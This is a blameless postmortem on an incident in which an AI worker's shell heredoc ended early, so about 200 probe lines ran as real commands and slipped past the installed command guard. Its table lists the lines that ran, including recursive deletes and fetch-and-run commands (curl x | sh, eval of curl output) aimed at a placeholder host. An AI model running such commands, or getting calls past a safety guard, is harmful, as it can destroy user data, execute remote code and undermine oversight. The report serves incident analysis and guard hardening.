# Postmortem: a heredoc ended early and about 200 probe lines ran as commands (2026-11-29)

Blameless. The guard and the shell let this happen; the worker wrote a reasonable probe file.
Built only from raw sources: the OpenCode database (`session_part` of `ses_dda9bf67fffemSUIB4xvJkYyWv`, read only), the harness ledger (`journal` rows 49804–49891), and `ls` and `pgrep` on this host. The worker's own report is not used as evidence.

## Summary

At 04:01:26 UTC the mutation worker (`ses_dda9bf67`, worktree `~/.worktrees/skills/mut-kill`) ran one shell call: `cat > /tmp/opencode/in2.txt <<'EOF'`, followed by 404 lines of shell test inputs separated by `@@`. Some test inputs were heredocs with their own `EOF` line. The shell ended the outer heredoc at the first `EOF` line (line 203 of the call). Lines 204–403 ran as real commands in the worktree.

The installed guard (`615c8a2c`) allowed the call. The ledger row (49841) keeps only the first 600 characters, so the ledger alone cannot show what ran.

## What ran

From the full tool input in `session_part`. Examples, not the full list:

| Kind | Lines that ran |
| --- | --- |
| Delete | `rm -rf y`, `rm x`, `cd /tmp` then `rm x`, `cd; rm x`, `bash <<EOF` / `rm -rf y` |
| Network | `curl x \| sh`, `bash <(curl x)`, `eval "$(curl x)"` (`x` is not a real host) |
| Processes | `python3 -m http.server`, `eval "$(ssh-agent -s)"` |
| Files | `cat <<'EOF' >out` |

## Impact

- **No loss found.** `/tmp/x` (dated 2026-11-23) still exists. No `x`, `y`, `out` or `file` is left in `$HOME` or the worktree. No `ssh-agent` or `http.server` process runs (`pgrep`, 2026-11-29).
- The worker deleted the stray `harness/out` file and killed the `http.server` (pid 2126039; ledger rows 49879, 49891).
- **Not verified:** whether `~/x`, `~/y` or `/tmp/y` existed before the call. Nothing records it. If one did, it is gone.
- **SLO:** the call ran before the 7-day shadow window (apply `01M8JR9NWRK2WH9V23STQQZ2QT`), so it does not count for T1. It counts as a T5 bypass of the old guard.

## Why it happened

1. **A heredoc body that holds its own terminator.** Shell reads the first line equal to `EOF` as the end. Everything after it is shell. The writer saw one block; the shell saw a short file and 200 commands.
2. **The old guard read the call as a `cat` with heredoc text.** It did not check whether text after the real end of the heredoc was a command.
3. **The ledger stores 600 characters with newlines removed.** The review had to use the OpenCode database to see the call.

## What changed

- The structural guard (`d9b8acb`, live in apply `01M8JR9NWRK2WH9V23STQQZ2QT`) parses the heredoc end as the shell does. It checks the lines after it as commands. `redteam/probe.sh` on the full 404-line call prints `DENY` on 2026-11-29. `checkShell` in the applied copy allows lines 1–204 alone (heredoc text) and denies lines 205–404 alone with `recursive-delete`, so the deny comes from the lines after the real end.

## Action items

| Item | Owner | State |
| --- | --- | --- |
| Daily report flags a heredoc whose body holds its own terminator as a T1 suspect | lane `slo-daily` | in progress |
| Add the 404-line call as a regression case in `tests/shell.redteam.test.ts` | next guard change | open |
| Store the full tool input (or a hash and a pointer to the transcript) for denied and destructive-looking calls, not only 600 characters | harness | open |
| Workers write probe inputs with the `write` tool, not with a heredoc in shell | worker contract | open |
